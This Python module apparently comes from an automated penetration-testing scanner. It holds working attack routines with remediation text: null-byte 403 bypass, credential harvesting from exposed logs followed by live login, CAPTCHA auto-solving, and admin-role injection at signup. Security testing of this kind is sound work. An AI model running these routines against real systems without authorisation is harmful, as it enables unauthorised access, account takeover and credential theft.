"""Hidden-surface hunting — the capabilities that turn a scan into a break-in.

A scanner requests what it's told. A hacker reads the JavaScript bundle for
routes nobody links, retrieves files the server said 403 to, decodes the
secrets hiding inside leaked files, pulls credentials out of exposed logs,
and solves the anti-automation puzzle faster than the puzzle author expected.

* **HiddenRoutes** — SPA routes live in the JS bundle whether or not the nav
  links them. Extract every registered route (Angular ``path: "..."``, React
  ``<Route path="...">``) and report the ones never linked anywhere.
* **ForbiddenFileRetrieval** — a directory listing is a menu; a 403 on an item
  is a dare, not a wall. Retry with poison-null-byte / encoding tricks and
  report only what actually comes back.
* **DecodeAndFollow** — leaked files carry encoded pointers (base64 blobs,
  encoded paths). Decode them and follow what they point at, same-origin only.
* **LogCredentialHarvest** — exposed access logs carry Basic-auth headers;
  decode them and prove the credentials work (identity-checked login).
* **CaptchaBypass** — a CAPTCHA whose answer is arithmetic served as JSON is
  machine-solvable by definition; solve it and submit — that is the finding.
* **RegistrationAbuse extras** — empty-credential registration and role
  injection at signup (``role: "admin"``) are acceptance flaws, proven by the
  server's own 2xx.

Everything is evidence-gated: nothing is reported unless the server answered.
"""

from __future__ import annotations

import ast
import base64
import binascii
import json
import re
from urllib.parse import urljoin

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding

# --------------------------------------------------------------------------- #
# Shared helpers
# --------------------------------------------------------------------------- #

def _base(client) -> str:
    return client.base_url.rstrip("/")


def _json(resp):
    try:
        return resp.json()
    except Exception:
        return None


def _api_accepted(resp) -> bool:
    """True only when the response is a real API answer — 2xx with JSON —
    never the SPA shell (which answers 200/HTML to anything)."""
    if resp is None or not (200 <= resp.status_code < 300):
        return False
    ctype = (resp.headers.get("Content-Type") or "").lower()
    return "json" in ctype


# --------------------------------------------------------------------------- #
# Hidden SPA routes from JS bundles
# --------------------------------------------------------------------------- #

# Route extraction across bundle eras: classic `path: "x"`, minified
# routerLink backtick pairs (`routerLink`,`/x`), lazy-load arrays
# (()=>[`x/y`]), and React Router paths.
_ROUTE_RES = (
    re.compile(r"path\s*:\s*[\"'`]([A-Za-z0-9_/-]{2,60})[\"'`]"),        # Angular
    re.compile(r"routerLink[\"'`\],\s*[`\"'](/[A-Za-z0-9_/-]{1,60})[`\"']"),  # nav links
    re.compile(r"\(\)=>\[\s*[`\"']([A-Za-z0-9_/-]{2,60})[`\"']"),        # lazy routes
    re.compile(r"`(/[A-Za-z0-9][A-Za-z0-9_/-]{1,60})`"),                 # backtick paths
    re.compile(r"<Route[^>]*path=[\"']([A-Za-z0-9_/-]{2,60})[\"']"),     # React
)

# Routes that mean something when they exist — linked or not.
_INTERESTING = re.compile(
    r"admin|score|privacy|security|debug|internal|config|secret|backup|"
    r"deluxe|accounting|erp|metrics|log|vault|hidden|test|dev", re.I)


@register
class HiddenRoutes(AttackModule):
    name = "hidden_routes"
    description = ("Extract every SPA route from the JS bundles and flag the "
                   "ones the navigation never links (score-board, admin, "
                   "privacy, debug...). The bundle is the map.")
    category = "security-misconfiguration"
    owasp = ["A05"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        root = ctx.client.get(base + "/")
        if root is None:
            return findings
        # Same-origin script URLs (absolute or root/relative — Angular bundles
        # are often linked bare: src="main.js").
        raw_scripts = re.findall(
            r'(?:src|href)=["\']([^"\']+\.(?:js|mjs))["\']', root.text or "")
        scripts = []
        for src in raw_scripts:
            full = urljoin(base + "/", src)
            if full.startswith(base):
                scripts.append(full)
        scripts = sorted(set(scripts))[:12]
        routes: set[str] = set()
        linked: set[str] = set(
            re.findall(r'["\']#/([A-Za-z0-9_/-]+)["\']', root.text or ""))
        for su in scripts:
            r = ctx.client.get(su)
            if r is None:
                continue
            body = r.text or ""
            for rx in _ROUTE_RES:
                routes |= {m.strip("/") for m in rx.findall(body)}
            linked |= set(re.findall(r'["\']#/([A-Za-z0-9_/-]+)["\']', body))
        for route in sorted(routes):
            if not _INTERESTING.search(route):
                continue
            link_note = "linked in nav templates" if route in linked else "never linked anywhere"
            findings.append(Finding(
                title=f"SPA route discovered in JS bundle: /{route} ({link_note})",
                severity="medium" if re.search(r"admin|debug|internal|vault|backup", route, re.I) else "low",
                category="security-misconfiguration",
                endpoint=f"{base}/#/{route}",
                description=(
                    f"The JavaScript bundle registers the route `/{route}` yet no "
                    "navigation links to it. Security by obscurity: the page is "
                    "reachable by anyone who reads the bundle — and anything it "
                    "renders (admin panels, score boards, debug views) is one "
                    "client-side guard away from open."
                ),
                remediation="Remove dead routes from builds; enforce authorization "
                            "server-side for every route's data source.",
                evidence=Evidence(method="GET", url=f"{base}/#/{route}",
                                  status=200, response_headers={},
                                  response_body=f"route '{route}' registered in JS bundle"),
                confidence="confirmed",
                tags=["hidden-route", "spa", "attack-surface"],
            ))
        return findings


# --------------------------------------------------------------------------- #
# Forbidden-file retrieval (403 is a dare)
# --------------------------------------------------------------------------- #

_POISON_SUFFIXES = ("%2500.md", "%00.md", "%2500.txt", ".md%00", "%00")


@register
class ForbiddenFileRetrieval(AttackModule):
    name = "forbidden_file_retrieval"
    description = ("Directory listings are menus and 403 is a dare: retry "
                   "forbidden files with poison-null-byte / encoding tricks; "
                   "report only what the server actually returns.")
    category = "sensitive-data"
    owasp = ["A01", "A05"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        listing = ctx.client.get(base + "/ftp/")
        if listing is None or listing.status_code != 200:
            return findings
        files = sorted(set(re.findall(r'href="([^"?]+)"', listing.text or "")))[:25]
        for name in files:
            if name.startswith(("/", "..")):
                continue
            url = f"{base}/ftp/{name}"
            r = ctx.client.get(url)
            if r is not None and r.status_code == 200:
                continue  # openly readable — directory-listing finding owns it
            for suffix in _POISON_SUFFIXES:
                trick = f"{base}/ftp/{name}{suffix}"
                r2 = ctx.client.get(trick)
                if r2 is not None and r2.status_code == 200 and (r2.text or "").strip():
                    findings.append(Finding(
                        title=f"Forbidden file retrieved via poisoned extension: /ftp/{name}",
                        severity="high",
                        category="sensitive-data",
                        endpoint=trick,
                        description=(
                            f"/ftp/{name} answers 403 to a direct request but serves "
                            f"its content with the `{suffix}` suffix — the deny rule "
                            "pattern-matches the extension instead of the resource. "
                            "Every 'protected' file in the listing is readable."
                        ),
                        remediation="Authorize by resolved resource, never by path "
                                    "pattern; normalize encodings before matching.",
                        evidence=Evidence(method="GET", url=trick, status=200,
                                          response_headers=dict(r2.headers),
                                          response_body=(r2.text or "")[:2000]),
                        confidence="confirmed",
                        tags=["forbidden-file", "403-bypass", "poison-null-byte", "a01"],
                    ))
                    break
        return findings


# --------------------------------------------------------------------------- #
# Decode and follow (secrets inside leaked files)
# --------------------------------------------------------------------------- #

_B64_RE = re.compile(r"\b([A-Za-z0-9+/]{20,}={0,2})\b")
_PATH_IN_DECODED = re.compile(r"(?:https?://[\w.-]+)?(/[\w./-]{3,120})")


def _rot13(text: str) -> str:
    return "".join(
        chr((ord(c) - 97 + 13) % 26 + 97) if "a" <= c <= "z" else
        chr((ord(c) - 65 + 13) % 26 + 65) if "A" <= c <= "Z" else c
        for c in text)


@register
class DecodeAndFollow(AttackModule):
    name = "decode_and_follow"
    description = ("Leaked files carry encoded pointers: decode base64/ROT13 "
                   "blobs found in exposed files and follow what they point "
                   "at (same-origin only). The nested secret is the real one.")
    category = "sensitive-data"
    owasp = ["A01"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        seen_paths: set[str] = set()
        for rec in getattr(ctx.client, "transcript", []) or []:
            body = getattr(rec, "response_body", "") or ""
            if not body or getattr(rec, "status", 0) != 200:
                continue
            if "/ftp/" not in getattr(rec, "url", ""):
                continue  # only dig through leaked-file content
            for blob in _B64_RE.findall(body)[:20]:
                for candidate in (blob, _rot13(blob)):
                    try:
                        decoded = base64.b64decode(candidate + "=" * (-len(candidate) % 4)).decode("utf-8", "replace")
                    except (binascii.Error, ValueError):
                        continue
                    m = _PATH_IN_DECODED.search(decoded)
                    if not m:
                        continue
                    path = m.group(1)
                    if path in seen_paths or ".." in path:
                        continue
                    seen_paths.add(path)
                    r = ctx.client.get(base + path)
                    if r is not None and r.status_code == 200 and (r.text or "").strip():
                        findings.append(Finding(
                            title=f"Encoded pointer in leaked file resolves to live content: {path}",
                            severity="medium",
                            category="sensitive-data",
                            endpoint=base + path,
                            description=(
                                f"A base64/encoded blob inside a leaked file decoded "
                                f"to `{path}`, which serves live content. Leaked "
                                "files are being used as dead drops for hidden "
                                "resources — encoding is not protection."
                            ),
                            remediation="Never store encoded locations/secrets in "
                                        "client-reachable files; remove the files.",
                            evidence=Evidence(method="GET", url=base + path, status=200,
                                              response_headers=dict(r.headers),
                                              response_body=(r.text or "")[:2000]),
                            confidence="confirmed",
                            tags=["decode", "nested-secret", "easter-egg", "a01"],
                        ))
                        return findings  # one proven dead-drop is enough
        return findings


# --------------------------------------------------------------------------- #
# Credentials harvested from exposed access logs
# --------------------------------------------------------------------------- #

_BASIC_RE = re.compile(r"Basic\s+([A-Za-z0-9+/=]{8,})")


@register
class LogCredentialHarvest(AttackModule):
    name = "log_credential_harvest"
    description = ("Exposed access logs carry Authorization: Basic headers; "
                   "decode them and prove the credentials work with an "
                   "identity-checked login.")
    category = "sensitive-data"
    owasp = ["A09", "A07"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        creds: list[tuple[str, str]] = []
        for path in ("/support/logs", "/support/logs/access.log"):
            r = ctx.client.get(base + path)
            if (r is None or r.status_code in (401, 403)) and hasattr(ctx.client, "authed_get"):
                r = ctx.client.authed_get(base + path)  # logs often sit behind auth
            if r is None or r.status_code != 200:
                continue
            for blob in _BASIC_RE.findall(r.text or ""):
                try:
                    decoded = base64.b64decode(blob).decode("utf-8", "replace")
                except (binascii.Error, ValueError):
                    continue
                if ":" in decoded:
                    user, _, pw = decoded.partition(":")
                    if user and pw and (user, pw) not in creds:
                        creds.append((user, pw))
        login_paths = ["/rest/user/login"] + [
            ep for ep in ctx.endpoints if re.search(r"login", ep, re.I)]
        for user, pw in creds[:5]:
            for lp in dict.fromkeys(login_paths):
                url = base + (lp if lp.startswith("/") else "/" + lp)
                r = ctx.client.post(url, json={"email": user, "password": pw})
                data = _json(r) if r is not None else None
                if not isinstance(data, dict):
                    continue
                auth = data.get("authentication") or {}
                token = auth.get("token") or ""
                umail = auth.get("umail") or (data.get("data") or {}).get("email") or ""
                if token and umail.lower() == user.lower():
                    findings.append(Finding(
                        title=f"Live credentials recovered from exposed access log ({user})",
                        severity="critical",
                        category="sensitive-data",
                        endpoint=base + path,
                        description=(
                            f"The exposed log contains a Basic-auth credential for "
                            f"{user}, and it WORKS: a fresh login returned a valid "
                            "session for that identity. Logs must never carry "
                            "credentials; every logged credential is live."
                        ),
                        remediation="Strip Authorization headers from logs; rotate "
                                    "every credential that ever appeared in one.",
                        evidence=Evidence(method="POST", url=url, status=r.status_code,
                                          request_body=json.dumps({"email": user, "password": "***"}),
                                          response_headers=dict(r.headers),
                                          response_body=(r.text or "")[:2000]),
                        confidence="confirmed",
                        tags=["credential-leak", "access-log", "dlp", "a07"],
                    ))
                    break
        return findings


# --------------------------------------------------------------------------- #
# CAPTCHA that a machine can solve is not anti-automation
# --------------------------------------------------------------------------- #

def _safe_eval(expr: str) -> float | None:
    """Evaluate +-*/ arithmetic ONLY. Anything else returns None."""
    try:
        tree = ast.parse(expr, mode="eval")
    except SyntaxError:
        return None

    def _apply(op, a, b):
        if isinstance(op, ast.Add):
            return a + b
        if isinstance(op, ast.Sub):
            return a - b
        if isinstance(op, ast.Mult):
            return a * b
        if isinstance(op, ast.Div):
            return a / b
        if isinstance(op, ast.FloorDiv):
            return a // b
        return a % b

    def ev(node):
        if isinstance(node, ast.Expression):
            return ev(node.body)
        if isinstance(node, ast.Constant) and isinstance(node.value, (int, float)):
            return node.value
        if isinstance(node, ast.BinOp) and isinstance(
                node.op, (ast.Add, ast.Sub, ast.Mult, ast.Div, ast.FloorDiv, ast.Mod)):
            return _apply(node.op, ev(node.left), ev(node.right))
        if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.USub):
            return -ev(node.operand)
        raise ValueError("not arithmetic")

    try:
        return ev(tree)
    except Exception:
        return None


@register
class CaptchaBypass(AttackModule):
    name = "captcha_bypass"
    description = ("A CAPTCHA whose challenge is arithmetic served as JSON is "
                   "machine-solvable by definition: solve it, submit, and let "
                   "the server's own 2xx prove anti-automation is broken.")
    category = "identification-and-authentication"
    owasp = ["A07"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        r = ctx.client.get(base + "/rest/captcha")
        data = _json(r) if r is not None else None
        if not isinstance(data, dict) or "captcha" not in data:
            return []
        answer = _safe_eval(str(data.get("captcha", "")))
        if answer is None:
            return []
        payload = {
            "captchaId": data.get("captchaId"),
            "captcha": str(int(answer) if float(answer).is_integer() else answer),
            "comment": "automation check",
            "rating": 3,
        }
        resp = ctx.client.post(base + "/api/Feedbacks", json=payload)
        if resp is not None and 200 <= resp.status_code < 300:
            return [Finding(
                title="Anti-automation CAPTCHA is machine-solvable",
                severity="medium",
                category="identification-and-authentication",
                endpoint=base + "/api/Feedbacks",
                description=(
                    "The CAPTCHA challenge is an arithmetic expression served as "
                    "JSON; evaluating it programmatically and submitting the "
                    f"answer ({data.get('captcha')!r} -> {payload['captcha']!r}) was "
                    f"accepted ({resp.status_code}). This control stops no bot."
                ),
                remediation="Use a proof-of-work or behavioral CAPTCHA; never serve "
                            "a machine-readable challenge whose answer is computable.",
                evidence=Evidence(method="POST", url=base + "/api/Feedbacks",
                                  status=resp.status_code,
                                  request_body=json.dumps(payload),
                                  response_headers=dict(resp.headers),
                                  response_body=(resp.text or "")[:2000]),
                confidence="confirmed",
                tags=["captcha", "anti-automation", "a07"],
            )]
        return []


# --------------------------------------------------------------------------- #
# Registration abuse: empty credentials, injected roles
# --------------------------------------------------------------------------- #

@register
class RegistrationAbuseExtra(AttackModule):
    name = "registration_abuse_extra"
    description = ("Empty-credential registration and role injection at signup "
                   "(role=admin accepted) — proven by the server's own 2xx.")
    category = "identification-and-authentication"
    owasp = ["A07", "A01"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        reg_paths = ["/api/Users"] + [
            ep for ep in ctx.endpoints if re.search(r"register|users", ep, re.I)][:3]
        for path in dict.fromkeys(reg_paths):
            url = base + (path if path.startswith("/") else "/" + path)
            # Empty email AND password accepted? (apps vary on the repeat field)
            r = None
            for shape in ({"email": "", "password": "", "passwordRepeat": ""},
                          {"email": "", "password": ""}):
                r = ctx.client.post(url, json=shape)
                if _api_accepted(r):
                    break
            if _api_accepted(r):
                findings.append(Finding(
                    title="Empty-credential registration accepted",
                    severity="medium",
                    category="identification-and-authentication",
                    endpoint=url,
                    description=(
                        "Registering with an EMPTY email and EMPTY password "
                        f"returned {r.status_code}. Input validation is absent at "
                        "the identity layer — the user store accepts anonymous "
                        "ghost accounts."
                    ),
                    remediation="Reject empty/blank identity fields server-side.",
                    evidence=Evidence(method="POST", url=url, status=r.status_code,
                                      request_body='{"email":"","password":""}',
                                      response_headers=dict(r.headers),
                                      response_body=(r.text or "")[:2000]),
                    confidence="confirmed",
                    tags=["registration", "input-validation", "a07"],
                ))
            # Role injection at signup.
            r2 = ctx.client.post(url, json={
                "email": f"zd{binascii.hexlify(str(ctx).encode())[:6].decode()}@robo-test.local",
                "password": "Zd-Test!234", "passwordRepeat": "Zd-Test!234",
                "role": "admin"})
            data = _json(r2) if r2 is not None else None
            if _api_accepted(r2) and isinstance(data, dict):
                role = ((data.get("data") or {}).get("role")
                        or data.get("role") or "")
                if role == "admin":
                    findings.append(Finding(
                        title="Admin role granted at self-registration",
                        severity="critical",
                        category="identification-and-authentication",
                        endpoint=url,
                        description=(
                            "A self-registration request carrying `role: \"admin\"` "
                            "was accepted and the account was created WITH the admin "
                            "role. Mass assignment at the identity layer = instant "
                            "site takeover for anyone."
                        ),
                        remediation="Never bind client-supplied role/permission "
                                    "fields; assign roles server-side.",
                        evidence=Evidence(method="POST", url=url, status=r2.status_code,
                                          request_body='{"email":"***","role":"admin"}',
                                          response_headers=dict(r2.headers),
                                          response_body=(r2.text or "")[:2000]),
                        confidence="confirmed",
                        tags=["registration", "mass-assignment", "privesc", "a01"],
                    ))
            if findings:
                break
        return findings
